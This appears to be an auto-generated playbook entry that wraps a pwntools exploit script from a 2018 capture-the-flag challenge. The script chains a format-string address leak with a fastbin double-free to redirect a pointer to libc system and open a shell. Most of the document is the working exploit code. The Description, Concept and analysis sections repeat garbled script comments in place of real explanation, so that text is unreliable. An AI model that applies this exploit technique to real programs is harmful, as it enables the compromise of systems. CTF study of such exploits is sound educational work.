# fastbin attack

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BB75EC7B1C34A5C1`
> Repository: susers/Writeups
> Original path: AWD/RedHat-2018/Pwn1/files_for_writeups/fastbin_attack.py
> Source: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/AWD/RedHat-2018/Pwn1/files_for_writeups/fastbin_attack.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- # env = {'LD_PRELOAD': ''} # io = process("", env = env) #  io = process("./pwn_redhat") #  io = process("./pwn_redhat_patch_2free") #  libc = ELF("")

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- # env = {'LD_PRELOAD': ''} # io = process("", env = env) #  io = process("./pwn_redhat") #  io = process("./pwn_redhat_patch_2free") #  libc = ELF("")

## Objective

Use the documented fastbin attack script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- fastbin attack
- miscellaneous
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- # env = {'LD_PRELOAD': ''} # io = process("", env = env) #  io = process("./pwn_redhat") #  io = process("./pwn_redhat_patch_2free") #  libc = ELF("")

**Expected:** The script's inputs and assumptions match the target.

### exploitation: fastbin attack

Run the documented fastbin attack script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
__Auther__ = 'M4x'

from pwn import *
from time import sleep
import sys
context.terminal = ["deepin-terminal", "-x", "sh", "-c"]

elf = ELF("./pwn_redhat")
if sys.argv[1] == "l":
    context.log_level = "debug"
    # env = {'LD_PRELOAD': ''}
    # io = process("", env = env)
    #  io = process("./pwn_redhat")
    #  io = process("./pwn_redhat_patch_2free")
    io = process("./pwn_redhat_patch_printf")
    libc = elf.libc

else:
    io = remote("localhost", 9999)
    #  libc = ELF("")

def DEBUG(cmd = ""):
    raw_input("DEBUG: ")
    gdb.attach(io, cmd)

def touch(size, content):
    io.sendlineafter(">>>", "touch")
    io.sendlineafter(":", str(size))
    io.sendlineafter(":", content)

def rm(idx):
    io.sendlineafter(">>>", "rm")
    io.sendlineafter(":", str(idx))

if __name__ == "__main__":
    #  DEBUG()
    io.sendlineafter(">>>", "%8$p..%9$p..")
    elfBase = int(io.recvuntil("..", drop = True), 16) - 0x13C0
    success("elfBase -> {:#x}".format(elfBase))
    libc.address = int(io.recvuntil("..", drop = True), 16) - 241 - libc.sym[u'__libc_start_main']
    success("libc.address -> {:#x}".format(libc.address))
    pause()

    fakeChunk = 0x202000 - 8 + 2 + elfBase
    success("fakeChunk -> {:#x}".format(fakeChunk))
    touch(0x10, '0000000')
    touch(0x10, '1111111')
    rm(0) # 0
    rm(1) # 0 -> 1
    rm(0) # 0 -> 1 -> 0

    touch(0x10, p64(fakeChunk)) # 1 -> 0 -> fakeChunk
    touch(0x10, '1111111') # 0 -> fakeChunk
    touch(0x10, '/bin/sh\0') # fakeChunk
    #  payload = 'aaaaaaaabbbbbbbbccccccccddddddddeeeeeeeegggggggg'
    #  DEBUG()
    payload = '\0' * (8 + 6) + p64(libc.sym[u'system']) * 3
    touch(0x10, payload)

    rm(0)

    io.interactive()
    io.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `susers/Writeups`
- Path: `AWD/RedHat-2018/Pwn1/files_for_writeups/fastbin_attack.py`
- Commit: `2b7977525e55889777895ac24b38ec87ca923d70`
- URL: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/AWD/RedHat-2018/Pwn1/files_for_writeups/fastbin_attack.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
